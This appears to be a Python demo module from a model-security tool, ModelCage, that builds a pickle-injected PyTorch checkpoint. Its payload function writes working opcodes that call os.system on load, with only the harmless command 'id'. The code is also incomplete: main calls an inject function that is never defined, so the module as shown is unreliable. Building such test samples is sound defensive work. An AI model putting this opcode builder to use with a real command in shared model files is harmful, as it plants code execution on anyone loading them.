"""Build a demo "injected" checkpoint: a real benign PyTorch file plus a harmless payload.

This is how the research datasets create injected malicious samples: a few pickle
opcodes are put in front of the checkpoint's data.pkl, so loading the file runs
``os.system(<command>)`` and then loads the original weights as normal.

The payload here is fixed and harmless: ``id`` (prints the current user). It runs
only when the file is *loaded*, which ModelCage does only inside its sandbox.
This tool never loads anything: it rewrites bytes.

    python -m modelcage.demo inject <benign pytorch_model.bin> <output.bin>
"""
import argparse
import struct
from pathlib import Path
import zipfile

COMMAND = 'id'


def payload(command=COMMAND):
    """PROTO 2, GLOBAL os.system, BINUNICODE command, TUPLE1, REDUCE, POP."""
    text = command.encode()
    return b'\x80\x02cos\nsystem\nX' + struct.pack('<I', len(text)) + text + b'\x85R0'


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    commands = parser.add_subparsers(dest='command', required=True)
    make = commands.add_parser('inject', help='Write an injected copy of a benign PyTorch checkpoint')
    make.add_argument('source', type=Path)
    make.add_argument('target', type=Path)
    args = parser.parse_args()
    print(inject(args.source, args.target))


if __name__ == '__main__':
    main()
